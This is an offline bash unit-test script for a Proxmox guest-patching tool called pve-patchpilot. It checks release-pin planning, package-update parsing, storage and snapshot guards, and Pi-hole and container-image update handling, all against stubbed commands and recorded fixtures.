#!/bin/bash
# Offline unit tests for pve-patchpilot. Usage: tests/run.sh   (no network, no guest access, no root changes)
set -u
HERE=$(cd "$(dirname "$0")" && pwd)
LIB=${PP_LIB_DIR:-$(cd "$HERE/../lib/pve-patchpilot" && pwd)}
export PP_TEST=1 PP_LIB_DIR=$LIB PP_FIXTURES=$HERE/fixtures PP_TEST_PATH=$HERE/stubs PP_RESOLV_CONF=$HERE/fixtures/resolv.conf
TMPDIR=$(mktemp -d); export TMPDIR   # every temporary file of the tests is in here
exec {ERR_FD}>&2 2>"$TMPDIR/stderr"; trap 'cat "$TMPDIR/stderr" >&$ERR_FD; rm -rf "$TMPDIR"' EXIT   # checked at the end
PP_CONF_DIR=$(mktemp -d); PP_STATE_DIR=$(mktemp -d); PP_LOCK=$(mktemp); export PP_CONF_DIR PP_STATE_DIR PP_LOCK
PP_PVE_DIR=$(mktemp -d); mkdir -p "$PP_PVE_DIR/qemu-server"; export PP_PVE_DIR   # g_kind: VMs = fixtures/qm/*.conf
for f in "$HERE"/fixtures/qm/*.conf; do : >"$PP_PVE_DIR/qemu-server/${f##*/}"; done
pass=0; fail=0
eq() { # name expected actual
    if [ "$2" == "$3" ]; then pass=$((pass+1)); printf '  ok   %s\n' "$1"
    else fail=$((fail+1)); printf '  FAIL %s\n       expected: %q\n       actual:   %q\n' "$1" "$2" "$3"; fi
}
plan() { # fixture args...
    local f=$1; shift
    python3 -I "$LIB/pinplan.py" --now 2026-11-28T12:00:00Z "$@" <"$PP_FIXTURES/$f" | tr '\t' ' ' | paste -sd'|'
}

echo "== pinplan (recorded immich releases, now=2026-11-28T12:00Z)"
eq "latest -> current"            "current v3.4.2"                       "$(plan immich-releases.json --current v3.4.2)"
eq "one patch behind -> bump"      "bump v3.4.2"                          "$(plan immich-releases.json --current v3.4.1)"
eq "minor behind -> bump latest"   "bump v3.4.2"                          "$(plan immich-releases.json --current v3.3.3)"
eq "patch policy stays on 3.3.x"   "beyond v3.4.2 minor|bump v3.3.6"      "$(plan immich-releases.json --current v3.3.3 --policy patch)"
eq "min-age holds newest"          "waiting v3.4.2 2026-11-18T20:14:51Z|bump v3.4.1" "$(plan immich-releases.json --current v3.3.3 --min-age 15)"
eq "major behind -> notify only"   "beyond v3.4.2 major"                  "$(plan immich-releases.json --current v2.9.0)"
eq "unpinned -> error"             "error release is not an explicit X.Y.Z pin" "$(plan immich-releases.json --current release)"
eq "no v prefix preserved"         "bump 3.4.2"                           "$(plan immich-releases.json --current 3.4.1)"
echo "== pinplan (synthetic: rc/draft ignored, notes, ack, age)"
eq "notes in 5.0.2 block bump"     "notes v5.0.3 v5.0.2(.env,docker-compose)" "$(plan releases-synthetic.json --current v5.0.1 --min-age 0)"
eq "ack 5.0.2 allows bump"         "bump v5.0.3"                          "$(plan releases-synthetic.json --current v5.0.1 --min-age 0 --ack v5.0.2)"
eq "age 3d: 5.0.3 too new"         "waiting v5.0.3 2026-11-27T00:00:00Z|notes v5.0.2 v5.0.2(.env,docker-compose)" "$(plan releases-synthetic.json --current v5.0.1)"
eq "4.1.5 minor policy -> 4.2.0"   "beyond v5.0.3 major|bump v4.2.0"      "$(plan releases-synthetic.json --current v4.1.5 --min-age 0)"
eq "major policy crosses majors"   "notes v5.0.3 v5.0.2(.env,docker-compose)" "$(plan releases-synthetic.json --current v4.2.0 --min-age 0 --policy major)"

# shellcheck disable=SC1090
. "$LIB/guests.sh"   # functions only (main is guarded)

echo "== apt simulation parsing"
eq "debian 12 sim"   "136 57"  "$(apt_sim_count <"$PP_FIXTURES/apt-sim-debian12.txt")"
eq "ubuntu 24.04 sim" "161 114" "$(apt_sim_count <"$PP_FIXTURES/apt-sim-ubuntu2404.txt")"
eq "name contains 'security' is not security" "3 1" "$(apt_sim_count <"$PP_FIXTURES/apt-sim-tricky.txt")"
eq "security pkg list" "baz" "$(apt_sim_security_pkgs <"$PP_FIXTURES/apt-sim-tricky.txt")"
eq "empty sim" "0 0" "$(apt_sim_count </dev/null)"
eq "security_pkgs apt: names from a -security origin" "baz" "$(gsh() { cat "$PP_FIXTURES/apt-sim-tricky.txt"; }; security_pkgs 1 apt-get | paste -sd' ')"
SF=$(mktemp); cp "$PP_FIXTURES/apt-sim-tricky.txt" "$SF"
eq "security_pkgs apt: from the saved simulation, no second one in the guest" "baz" "$(gsh() { echo "called"; }; security_pkgs 1 apt-get "$SF" | paste -sd' ')"
eq "pending_pkgs apt: keeps the simulation it ran" "same" "$(gsh() { cat "$PP_FIXTURES/apt-sim-tricky.txt"; }; : >"$SF"; pending_pkgs 1 apt-get "$SF" >/dev/null; cmp -s "$SF" "$PP_FIXTURES/apt-sim-tricky.txt" && echo same)"
rm -f "$SF"
eq "security_pkgs dnf: check-update --security, arch stripped" "openssl-libs|kernel" \
   "$(gsh() { [[ $2 == *--security* ]] && printf 'openssl-libs.x86_64   1:3.2.2-16.el10_0.4   baseos\nkernel.x86_64   6.12.0-55.43.1.el10_0   baseos\n'; }; security_pkgs 1 dnf | paste -sd'|')"

echo "== failed-unit filtering"
fu=$'wtmpdb-rotate.timer not-found failed failed wtmpdb-rotate.timer\nnetplan-configure.service loaded failed failed Netplan Backend Configuration\nb.service loaded failed failed B'
eq "real failed units" "b.service netplan-configure.service" "$(failed_units_filter <<<"$fu" | paste -sd' ')"
eq "stale (not-found) units" "wtmpdb-rotate.timer" "$(stale_units_filter <<<"$fu" | paste -sd' ')"
eq "no failed units" "" "$(failed_units_filter </dev/null)"
eq "units_ignore_filter globs" "b.service" "$(printf 'netplan-configure.service\nb.service\nx.timer\n' | units_ignore_filter 'netplan-* *.timer' | paste -sd' ')"
eq "units_ignore_filter empty globs" "a b" "$(printf 'a\n\nb\n' | units_ignore_filter '' | paste -sd' ')"

echo "== guest disk space"
DFK='Filesystem                       1024-blocks      Used Available Capacity Mounted on
/dev/mapper/pve-vm--104--disk--0    32895696  32878900         0     100% /
none                                     492         4       488       1% /dev
tmpfs                               31777256         0  31777256       0% /dev/shm
overlay                            514937088 321770324 166935980      66% /var/lib/docker/overlay2/bd7a/merged
/dev/mapper/pve-vm--104--disk--0    32895696  32878900         0     100% /srv/bind
/dev/mapper/pve-vm--104--disk--1    10255636   9332000    923636      91% /srv/my media
192.168.10.9:/export                 99999999  99999999         0     100% /mnt/nas
//srv/share                         99999999  99999999         0     100% /mnt/smb
rpool/data/subvol-105-disk-0         8388608   1048576   7340032      13% /
/dev/loop3                             56960     56960         0     100% /snap/core20/2318'
eq "guest_disks keeps own filesystems" $'/\t100\t0|/srv/my media\t91\t901|/\t13\t7168' "$(guest_disks <<<"$DFK" | paste -sd'|')"
eq "guest_disks empty" "" "$(guest_disks </dev/null)"

echo "== ping_plan"
PING_STYLE=auto
eq "hc start"   "GET https://hc-ping.com/abc/start" "$(ping_plan https://hc-ping.com/abc/ start)"
eq "hc success" "POST https://hc-ping.com/abc"      "$(ping_plan https://hc-ping.com/abc success)"
eq "hc fail"    "POST https://hc-ping.com/abc/fail" "$(ping_plan https://hc-ping.com/abc fail)"
eq "kuma start (none)" "" "$(ping_plan 'http://k:3001/api/push/tok?status=up&msg=OK&ping=' start)"
eq "kuma success" "GET http://k:3001/api/push/tok?status=up"   "$(ping_plan 'http://k:3001/api/push/tok?status=up&msg=OK&ping=' success)"
eq "kuma fail"    "GET http://k:3001/api/push/tok?status=down" "$(ping_plan http://k:3001/api/push/tok fail)"
eq "empty url" "" "$(ping_plan '' success)"
PING_STYLE=kuma; eq "forced kuma style" "GET https://x/y?status=up" "$(ping_plan https://x/y success)"; PING_STYLE=auto

echo "== tags and ordering (stub pct)"
t() { MODE=auto; OS_UPDATE=1; apply_tags "$1"; echo "$MODE $OS_UPDATE"; }
eq "notify tag"                 "notify 1"        "$(t 100)"
eq "no tags"                    "auto 1"          "$(t 103)"
eq "exclude beats notify + sec" "exclude security" "$(t 106)"
MODE=exclude; OS_UPDATE=1; apply_tags 100
eq "notify tag can't un-exclude a conf exclude" "exclude" "$MODE"
ORDER_LAST="105 103"
eq "order: normal, tagged-last, ORDER_LAST" "100 106 102 105 103" "$(order_guests 103 100 102 105 106 | paste -sd' ')"
ORDER_LAST=""
eq "order without ORDER_LAST" "100 103 102" "$(order_guests 100 102 103 | paste -sd' ')"
sg() { ( g_cfg() { [[ " 100 102 103 106 " == *" $1 "* ]] && "$(g_cli "$1")" config "$1"; }; log() { echo "$*"; }; sel=(); sel_guests "$@"; echo "${sel[*]}" ); }
eq "--guest twice: both, in run order"  "100 102" "$(sg 102 100)"
eq "--guest: a repeated ID runs once"   "103"     "$(sg 103 103)"
eq "--guest: one unknown ID stops all"  "ERROR: guest 999 does not exist" "$(sg 100 999)"

echo "== storage pools (stub pvesh/lvs/zpool)"
eq "guest_storages skips bind mounts" "local-lvm" "$(guest_storages 100 | paste -sd' ')"
eq "storages multi" "local-lvm zfs1" "$(guest_storages 102 | paste -sd' ')"
eq "spec lvmthin" "lvmthin pve/data" "$(storage_pool_spec local-lvm)"
eq "spec zfs (pool root)" "zfs zfs1" "$(storage_pool_spec zfs1)"
eq "spec dir, nfs, rbd -> pvesm (generic guard)" "pvesm local|pvesm nfs1|pvesm ceph1" "$(storage_pool_spec local)|$(storage_pool_spec nfs1)|$(storage_pool_spec ceph1)"
eq "spec pbs -> none (backups, not guest disks)" "none pbs" "$(storage_pool_spec pbs1)"
eq "zfs_storage_dataset: full dataset; not zfs -> nothing" "zfs1/subvols|" "$(zfs_storage_dataset zfs1)|$(zfs_storage_dataset local)"
eq "storage_type" "pbs|rbd|" "$(storage_type pbs1)|$(storage_type ceph1)|$(storage_type nope)"
eq "spec missing" "none unknown" "$(storage_pool_spec nope)"
THIN_POOL=""; THIN_MAX_DATA_PCT=90; THIN_MAX_META_PCT=80; ZFS_MAX_CAP_PCT=85
STUB_LVS="83.4 3.0" STUB_ZPOOL_CAP=40 guest_pools_ok 102; eq "both pools fine" "0" "$?"
STUB_LVS="91.0 3.0"; export STUB_LVS; guest_pools_ok 100; eq "lvm data over 90 -> refuse" "1" "$?"
STUB_LVS="50 81"; guest_pools_ok 100; eq "lvm meta over 80 -> refuse" "1" "$?"
STUB_LVS="50 3"; STUB_ZPOOL_CAP=86; export STUB_ZPOOL_CAP; guest_pools_ok 102; eq "zfs over 85 -> refuse" "1" "$?"
eq "msg lists each storage" "local-lvm: thin pool pve/data data=50% meta=3%; zfs1: zpool zfs1 capacity=86%" "$THIN_MSG"
unset STUB_LVS STUB_ZPOOL_CAP
echo "== generic storage guard (pvesm status: directory/qcow2, NFS, CIFS, Ceph, ...)"
STORAGE_MAX_PCT=92; STORAGE_WARN_PCT=85
pool_ok pvesm nfs1; eq "pvesm 10% -> ok, no warning" "0|storage nfs1 used=10.0%|" "$?|$POOL_MSG|$POOL_WARN"
STUB_PVESM_USED=87000000 pool_ok pvesm nfs1; eq "pvesm 87% -> warn, still ok" "0|storage nfs1 at 87.0% (warning from 85%, updates refused from 92%)" "$?|$POOL_WARN"
STUB_PVESM_USED=93500000 pool_ok pvesm ceph1; eq "pvesm 93.5% -> refused" "1|storage ceph1 used=93.5%" "$?|$POOL_MSG"
STUB_PVESM_STATE=inactive pool_ok pvesm nfs1; eq "inactive storage -> no guard, said so" "0|storage nfs1: no usage reported (inactive)" "$?|$POOL_MSG"
THIN_POOL=pve/data; guest_pools_ok 102; eq "forced THIN_POOL ignores zfs" "thin pool pve/data data=83.4% meta=3.0%" "$THIN_MSG"; THIN_POOL=""
echo "== pool early warning (THIN_WARN_* / ZFS_WARN_CAP_PCT)"
eq "pct_level ok/warn/over/edges" "ok warn over warn over" "$(pct_level 79.9 80 90) $(pct_level 85.15 80 90) $(pct_level 90 80 90) $(pct_level 80 80 90) $(pct_level 95 90 90)"
THIN_WARN_DATA_PCT=80; THIN_WARN_META_PCT=70; ZFS_WARN_CAP_PCT=75; export STUB_LVS STUB_ZPOOL_CAP
STUB_LVS="66.3 3.1"; STUB_ZPOOL_CAP=40; guest_pools_ok 102; eq "below warn: rc 0, no warnings" "0|" "$?|$POOL_WARNS"
STUB_LVS="85.15 3.1"; guest_pools_ok 100; eq "lvm data 85 -> warn, still ok" "0|lvmthin:pve/data	thin pool pve/data data at 85.15% (warning from 80%, updates refused from 90%)" "$?|$POOL_WARNS"
STUB_LVS="50 75"; guest_pools_ok 100; eq "lvm meta 75 -> meta warn" "0|lvmthin:pve/data	thin pool pve/data metadata at 75% (warning from 70%, updates refused from 80%)" "$?|$POOL_WARNS"
STUB_LVS="91 3"; guest_pools_ok 100; eq "over max: refuse, no warn" "1|" "$?|$POOL_WARNS"
STUB_LVS="82 3"; STUB_ZPOOL_CAP=78; guest_pools_ok 102; eq "both pools warn: 2 lines" "0|lvmthin:pve/data zfs:zfs1" "$?|$(cut -f1 <<<"$POOL_WARNS" | paste -sd' ')"
THIN_POOL=pve/data; guest_pools_ok 102; eq "forced THIN_POOL warn key" "lvmthin:pve/data" "$(cut -f1 <<<"$POOL_WARNS")"; THIN_POOL=""
THIN_WARN_DATA_PCT=90; STUB_LVS="85 3"; guest_pools_ok 100; eq "warn = max disables warning" "" "$POOL_WARNS"; THIN_WARN_DATA_PCT=80
unset STUB_LVS STUB_ZPOOL_CAP

echo "== dns guest detection / ORDER_LAST expansion"
PP_RESOLV_CONF=$PP_FIXTURES/resolv.conf
eq "static ip nameserver" "103" "$(dns_guests | paste -sd' ')"
PP_RESOLV_CONF=$PP_FIXTURES/resolv-two.conf
eq "dhcp guest via lxc-info + static" "103 105" "$(dns_guests | paste -sd' ')"
PP_RESOLV_CONF=$PP_FIXTURES/resolv.conf
ORDER_LAST="105 dns"; eq "expand 105 dns" "105 103 " "$(expand_order_last)"
ORDER_LAST="103 dns 105"; eq "expand dedupe" "103 105 " "$(expand_order_last)"
ORDER_LAST="dns"; eq "order with dns token" "100 102 103" "$(order_guests 103 100 102 | paste -sd' ')"
PP_RESOLV_CONF=/dev/null; eq "no nameservers" "" "$(dns_guests)"; PP_RESOLV_CONF=$PP_FIXTURES/resolv.conf

echo "== snapshots (stub pvesh)"
SNAP_PREFIX=patchpilot
eq "only prefixed, sorted" "patchpilot-20261128-1024 patchpilot-20261128-1024-2 patchpilot-20261128-1027" "$(snap_list 106 | paste -sd' ')"
DRY_RUN=1
eq "prune keep 2 (dry)" "  would delete snapshot patchpilot-20261128-1024" "$(snap_prune 106 2)"
eq "prune keep 5 (dry)" "" "$(snap_prune 106 5)"
DRY_RUN=0; snap_prune 106 1 >/dev/null
eq "prune keep 1 (real, stub)" "DELSNAP 106 patchpilot-20261128-1024|DELSNAP 106 patchpilot-20261128-1024-2" "$(paste -sd'|' "$PP_STATE_DIR/stub.log")"

echo "== app spec helpers"
eq "immich alias" "pin:/srv/im:IMMICH_VERSION:immich-app/immich:minor" "$(normalise_app immich:/srv/im)"
eq "app_dir pin"     "/srv/x" "$(app_dir pin:/srv/x:APP_VERSION:o/r:patch)"
eq "app_dir compose" "/srv/y" "$(app_dir compose:/srv/y)"
eq "app_dir helper"  ""       "$(app_dir helper)"

echo "== fstrim before snapshot (stub pct)"
eq "fstrim_summary 2 volumes" "13.4 GiB trimmed (2 volumes)" "$(fstrim_summary <"$PP_FIXTURES/fstrim-100.txt")"
eq "fstrim_summary small"     "512 B trimmed (1 volume)"     "$(fstrim_summary <<<'/var/lib/lxc/1/rootfs/: 512 B (512 bytes) trimmed')"
eq "fstrim_summary nothing"   "0 B trimmed (0 volumes)"      "$(fstrim_summary </dev/null)"
tg() { ( : >"$PP_STATE_DIR/stub.log"; LOG_LINES=$(mktemp); log() { printf '%s\n' "$*" >>"$LOG_LINES"; }
         trim_guest "$1"; r=$?; printf '%s|%s|%s' "$r" "$(paste -sd' ' "$PP_STATE_DIR/stub.log")" "$(paste -sd' ' "$LOG_LINES")"; rm -f "$LOG_LINES" ); }
FSTRIM=1 DRY_RUN=0; eq "trim CT: runs pct fstrim, logs summary" "0|FSTRIM 100|  fstrim: 13.4 GiB trimmed (2 volumes)" "$(tg 100)"
eq "trim VM: skipped"         "0||"                           "$(tg 900)"
FSTRIM=0; eq "FSTRIM=0: skipped"  "0||"                       "$(tg 100)"; FSTRIM=1
DRY_RUN=1; eq "dry-run: only logs" "0||  would fstrim"        "$(tg 100)"; DRY_RUN=0
STUB_FSTRIM_RC=1; export STUB_FSTRIM_RC; eq "fstrim failure never fails the guest" "0|FSTRIM 100|  WARN: fstrim failed (continuing): /var/lib/lxc/100/rootfs/mnt/disk1: 7.8 GiB (8350269440 bytes) trimmed" "$(tg 100)"; unset STUB_FSTRIM_RC
pg() { ( RUN_DIR=$(mktemp -d); log() { :; }; STUB_LVS=$1 pools_guard 100; r=$?; printf '%s|%s' "$r" "$(cat "$RUN_DIR/notices" 2>/dev/null)"; rm -rf "$RUN_DIR" ); }
eq "pools_guard warn -> notice, rc 0" "0|- thin pool pve/data data at 85% (warning from 80%, updates refused from 90%). Free space: prune old snapshots, delete unused guests/images; containers are trimmed before each snapshot" "$(pg '85 3')"
eq "pools_guard ok -> no notice"  "0|"  "$(pg '60 3')"
eq "pools_guard over -> rc 1"     "1|"  "$(pg '95 3')"

echo "== vzdump fallback helpers / OS summary (stub pvesh/pvesm; recorded dnf/apk output)"
eq "vzdump_filter: ours only, oldest first" "local:backup/vzdump-lxc-196-2026_11_29-13_09_17.tar.zst local:backup/vzdump-lxc-196-2026_11_29-13_11_41.tar.zst" "$(vzdump_filter 196 <"$PP_FIXTURES/vzdump-content.json" | paste -sd' ')"
eq "vzdump_filter: bad json -> nothing" "" "$(vzdump_filter 196 <<<'storage error')"
vp() { ( : >"$PP_STATE_DIR/stub.log"; log() { printf '%s\n' "$*"; }; NODE=pve VZDUMP_STORAGE=local vzdump_prune 196 "$1" >/dev/null; paste -sd' ' "$PP_STATE_DIR/stub.log" ); }
DRY_RUN=0
eq "vzdump_prune keep 1: deletes only our oldest" "PVESM-FREE local:backup/vzdump-lxc-196-2026_11_29-13_09_17.tar.zst" "$(vp 1)"
eq "vzdump_prune keep 5: nothing"  "" "$(vp 5)"
eq "vzdump_prune keep 0: never the user's own" "PVESM-FREE local:backup/vzdump-lxc-196-2026_11_29-13_09_17.tar.zst PVESM-FREE local:backup/vzdump-lxc-196-2026_11_29-13_11_41.tar.zst" "$(vp 0)"
eq "restore_hint CT backup" "pct stop 100; pct restore 100 local:backup/x.tar.zst --force --storage local-lvm" "$(restore_hint 100 local:backup/x.tar.zst)"
eq "restore_hint VM backup" "qm stop 900; qmrestore local:backup/y.vma.zst 900 --force --storage local-lvm" "$(restore_hint 900 local:backup/y.vma.zst)"
eq "restore_hint snapshot"  "pct rollback 100 patchpilot-20261129-0345" "$(restore_hint 100 patchpilot-20261129-0345)"
eq "restore_hint none"      "no backup recorded" "$(restore_hint 100 none)"
eq "OS summary dnf (Alma 10)"   "6 installed, 136 upgraded" "$(os_update_summary dnf <"$PP_FIXTURES/dnf-upgrade-alma10.txt")"
eq "OS summary dnf nothing"     "nothing to do" "$(os_update_summary dnf <<<$'Last metadata expiration check: 0:00:01 ago.\nDependencies resolved.\nNothing to do.\nComplete!')"
eq "OS summary apk (Alpine 3.24)" "3 upgraded" "$(os_update_summary apk <"$PP_FIXTURES/apk-upgrade-alpine324.txt")"
eq "OS summary apk mixed"       "1 installed, 2 upgraded" "$(os_update_summary apk <<<$'(1/4) Installing a (1)\n(2/4) Upgrading b (1 -> 2)\n(3/4) Upgrading c (1 -> 2)\n(4/4) Executing busybox-1.37.trigger\nOK: 10 MiB in 34 packages')"
eq "OS summary apt: first line only" "96 upgraded, 0 newly installed, 0 to remove and 0 not upgraded." "$(os_update_summary apt-get <<<$'x\n96 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.\n0 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.')"

echo "== generalisation: locale, Debian successor, cluster guard, OpenRC guests"
eq "host-side locale forced" "C.UTF-8 C.UTF-8" "$LANG $LC_ALL"
eq "guest env forces locale" "1" "$(printf '%s\n' "${GSH_ENV[@]}" | grep -cx 'LC_ALL=C.UTF-8')"
eq "pve_major: 9, 8, garbage -> empty" "9|8|" "$(pve_major 'pve-manager/9.1.2/abcdef (running kernel: 6.17.2-1-pve)')|$(pve_major 'pve-manager/8.4.1/x')|$(pve_major 'nope')"
eq "next codename map" "trixie forky duke |" "$(next_debian_codename bookworm) $(next_debian_codename trixie) $(next_debian_codename forky) $(next_debian_codename sid)|"
cg() { ( NOTIFIED=$(mktemp); notify() { printf '%s|' "$1" >>"$NOTIFIED"; }; log() { :; }
         PP_STATE_DIR=$(mktemp -d); [ "$1" = cluster ] && : >"$PP_PVE_DIR/corosync.conf"
         ALLOW_CLUSTER=$2 DRY_RUN=$3; cluster_guard; r=$?; cluster_guard >/dev/null; printf '%s|%s' "$r" "$(cat "$NOTIFIED")"
         rm -f "$PP_PVE_DIR/corosync.conf" "$NOTIFIED"; rm -rf "$PP_STATE_DIR" ); }
eq "single node: runs"                "0|" "$(cg single 0 0)"
eq "cluster: refuses, notifies once"  "1|pve: test refused (cluster node)|" "$(PP_TAG=test NODE=pve cg cluster 0 0)"
eq "cluster + dry-run: refuses, no notify" "1|" "$(cg cluster 0 1)"
eq "cluster + ALLOW_CLUSTER=1: runs"  "0|" "$(cg cluster 1 0)"
# guest-side init scripts, run locally against stub rc-status / systemctl (PATH = stub dir only)
gi() { # kind(openrc|systemd|none) runlevel rcstatus-file script -> output
    local d; d=$(mktemp -d); ln -s "$(command -v sed)" "$(command -v grep)" "$(command -v cat)" "$d/"
    case $1 in
      openrc)  printf '#!/bin/sh\ncase "$1" in --crashed) printf "%%s" "$CRASHED"; [ -n "$CRASHED" ];; --runlevel) echo "$RL";; *) cat "$RCS";; esac\n' >"$d/rc-status" ;;
      systemd) printf '#!/bin/sh\ncase "$1" in is-system-running) echo degraded;; *) printf "foo.service loaded failed failed Foo\\nbar.timer not-found failed failed bar\\n";; esac\n' >"$d/systemctl" ;;
    esac
    chmod +x "$d"/* 2>/dev/null
    RL=$2 RCS=$3 CRASHED=${CRASHED:-} env PATH="$d" /bin/sh -c "$4"; rm -rf "$d"
}
RCS_OK=$(mktemp); printf 'Runlevel: default\n crond  [  started  ]\n' >"$RCS_OK"
RCS_ST=$(mktemp); printf 'Runlevel: default\n crond  [  starting  ]\n' >"$RCS_ST"
eq "openrc crashed -> failed units" "crond sshd" "$(CRASHED=$'crond\nsshd\n' gi openrc default "$RCS_OK" "$GUEST_FAILED_SH" | failed_units_filter | paste -sd' ')"
eq "openrc none crashed"           ""          "$(gi openrc default "$RCS_OK" "$GUEST_FAILED_SH" | failed_units_filter)"
eq "systemd failed units unchanged" "foo.service" "$(gi systemd x x "$GUEST_FAILED_SH" | failed_units_filter)"
eq "no init: nothing"              ""          "$(gi none x x "$GUEST_FAILED_SH")"
eq "openrc boot: default + started"   "running"  "$(gi openrc default "$RCS_OK" "$GUEST_BOOTSTATE_SH")"
eq "openrc boot: a service starting"  "starting" "$(gi openrc default "$RCS_ST" "$GUEST_BOOTSTATE_SH")"
eq "openrc boot: still in sysinit"    "starting" "$(gi openrc sysinit "$RCS_OK" "$GUEST_BOOTSTATE_SH")"
eq "systemd boot state passthrough"   "degraded" "$(gi systemd x x "$GUEST_BOOTSTATE_SH")"
eq "no init: running"                 "running"  "$(gi none x x "$GUEST_BOOTSTATE_SH")"
rm -f "$RCS_OK" "$RCS_ST"

echo "== pihole_state / pihole app step (failed version check must not read as current)"
PH_CUR=$'Core version is v6.6 (Latest: v6.6)\nWeb version is v6.6.1 (Latest: v6.6.1)\nFTL version is v6.9 (Latest: v6.9)'
PH_OLD=$'Core version is v6.5 (Latest: v6.6)\nWeb version is v6.6.1 (Latest: v6.6.1)\nFTL version is v6.9 (Latest: v6.9)'
PH_NA=$'Core version is v6.6 (Latest: N/A)\nWeb version is v6.6.1 (Latest: v6.6.1)\nFTL version is v6.9 (Latest: v6.9)'
PH_NA_OLD=$'Core version is v6.6 (Latest: N/A)\nWeb version is v6.6.1 (Latest: v6.6.1)\nFTL version is v6.8 (Latest: v6.9)'
eq "pihole all latest"        current  "$(pihole_state <<<"$PH_CUR")"
eq "pihole one behind"        outdated "$(pihole_state <<<"$PH_OLD")"
eq "pihole Latest N/A"        unknown  "$(pihole_state <<<"$PH_NA")"
eq "pihole Latest empty"      unknown  "$(pihole_state <<<'Core version is v6.6 (Latest: )')"
eq "pihole N/A + behind"      outdated "$(pihole_state <<<"$PH_NA_OLD")"
eq "pihole not found"         unknown  "$(pihole_state <<<'sh: 1: pihole: not found')"
eq "pihole empty output"      unknown  "$(pihole_state </dev/null)"
ph_step() { # stdout rc phase -> "rc|APP_LOG|notices"
    ( RUN_DIR=$(mktemp -d); APP_LOG=""
      gsh() { printf '%s\n' "$PH_OUT"; return "$PH_RC"; }
      PH_OUT=$1 PH_RC=$2; app_step 103 pihole pihole "$3" >/dev/null 2>&1; r=$?
      printf '%s|%s|%s' "$r" "$APP_LOG" "$(grep -c 'Pi-hole not updated' "$RUN_DIR/notices" 2>/dev/null)" | tr '\n' ' '
      rm -rf "$RUN_DIR" )
}
eq "step current (no notice)"  "0|pihole current; |"   "$(ph_step "$PH_CUR" 0 apply)"
eq "step not found -> skip+notice" "2|pihole: version check failed (rc=127); |1" "$(ph_step 'sh: 1: pihole: not found' 127 apply)"
eq "step rc0 but no Latest -> skip" "2|pihole: version check failed (rc=0); " "$(ph_step 'garbage' 0 apply | cut -d'|' -f1-2)"
eq "step outdated plan"       "0|pihole: would run" "$(ph_step "$PH_OLD" 0 plan | cut -d'|' -f1-2 | sed 's/: Core.*(would run.*/: would run/')"

ph_up() { # versions-before versions-after rc-after -> "rc|changed|APP_LOG": pihole -up itself always exits 0, as the real one does
    ( RUN_DIR=$(mktemp -d); APP_LOG="" APP_CHANGED=0; echo "$1" >"$RUN_DIR/v"; echo 0 >"$RUN_DIR/rc"; A=$2 R=$3
      gsh() { case $2 in *-up*) echo "Unable to complete update"; echo "$A" >"$RUN_DIR/v"; echo "$R" >"$RUN_DIR/rc" ;; *) cat "$RUN_DIR/v"; return "$(cat "$RUN_DIR/rc")" ;; esac; }
      app_step 103 pihole pihole apply >/dev/null 2>&1; r=$?; printf '%s|%s|%s' "$r" "$APP_CHANGED" "$APP_LOG"; rm -rf "$RUN_DIR" )
}
eq "pihole -up worked -> changed"                  "0|1|pihole: Core=v6.6 Web=v6.6.1 FTL=v6.9 ; " "$(ph_up "$PH_OLD" "$PH_CUR" 0)"
eq "pihole -up exits 0 but still behind -> failed" "1|0|pihole -up FAILED" "$(ph_up "$PH_OLD" "$PH_OLD" 0 | sed 's/ (after.*//')"
eq "pihole broken by the update -> failed"         "1|0|pihole -up FAILED" "$(ph_up "$PH_OLD" 'no pihole-FTL' 1 | sed 's/ (after.*//')"
eq "updated, Latest unknown -> the health check decides" "0|1" "$(ph_up "$PH_OLD" "$PH_NA" 0 | cut -d'|' -f1-2)"

echo "== image download failures: retried, then left alone (no rollback)"
pull_t() { # APP failing-pulls -> "rc|changed|version in .env|pulls|up ran|notices|APP_LOG"
    ( RUN_DIR=$(mktemp -d); D=$RUN_DIR/app; mkdir "$D"; echo "APP_V=v1.0.0" >"$D/.env"; : >"$RUN_DIR/pulls"; APP_LOG="" APP_CHANGED=0 GL=CT F=$2 COMPOSE_PREFLIGHT=0 SECURITY_RADAR=0
      compose_check() { return 0; }; sleep() { :; }; approved() { :; }; hold() { :; }
      gh_api() { echo '[{"tag_name":"v1.1.0","published_at":"2026-01-01T00:00:00Z","body":""}]'; }
      gsh() { case $2 in
          *"compose pull"*) echo x >>"$RUN_DIR/pulls"; [ "$(wc -l <"$RUN_DIR/pulls")" -gt "$F" ] ;;
          *"compose up"*) : >"$RUN_DIR/up"; echo "1 container(s) on new image" ;;
          *) shift; sh -c "$1" sh "${@:2}" ;; esac; }
      app_step 102 beta "${1/DIR/$D}" apply >/dev/null 2>&1; r=$?
      printf '%s|%s|%s|%s|%s|%s|%s' "$r" "$APP_CHANGED" "$(cut -d= -f2 "$D/.env")" "$(wc -l <"$RUN_DIR/pulls")" "$([ -e "$RUN_DIR/up" ] && echo up || echo no)" \
          "$(grep -c 'could not be downloaded' "$RUN_DIR/notices" 2>/dev/null)" "${APP_LOG//$D/DIR}"; rm -rf "$RUN_DIR" )
}
eq "pin: download fails once -> retried, updated"      "0|1|v1.1.0|2|up|" "$(pull_t pin:DIR:APP_V:o/r:minor 1 | cut -d'|' -f1-6)"
eq "pin: download keeps failing -> .env back, rc 2"    "2|0|v1.0.0|3|no|1|APP_V v1.0.0 -> v1.1.0; APP_V stays v1.0.0, compose DIR: images not downloaded, nothing changed; " "$(pull_t pin:DIR:APP_V:o/r:minor 9)"
eq "compose: download keeps failing -> rc 2, notice"   "2|0|v1.0.0|3|no|1|compose DIR: images not downloaded, nothing changed; " "$(pull_t compose:DIR 9)"
eq "compose: download works -> updated"                "0|1|v1.0.0|1|up|" "$(pull_t compose:DIR 0 | cut -d'|' -f1-6)"

echo "== status_json"
r=$(mktemp); n=$(mktemp)
printf '%s\n' 'ct=102 name=beta status=updated pkgs=3 sec=1 apps="IMMICH_VERSION v3.4.1 -> v3.4.2; " snap=patchpilot-20261128-0330' \
              'ct=103 name=dns status=rolled-back reason="health: check failed: dns:192.168.10.2:debian.org; "' >"$r"
printf -- '- CT100 alpha: Debian 12 -> 13 available\n' >"$n"
status_json "$PP_STATE_DIR/s.json" guests 2026-11-28T03:30:00+0100 "$r" "$n"
eq "status json fields" "updated|v3.4.1 -> v3.4.2|rolled-back|1|1|CT100 alpha: Debian 12 -> 13 available" \
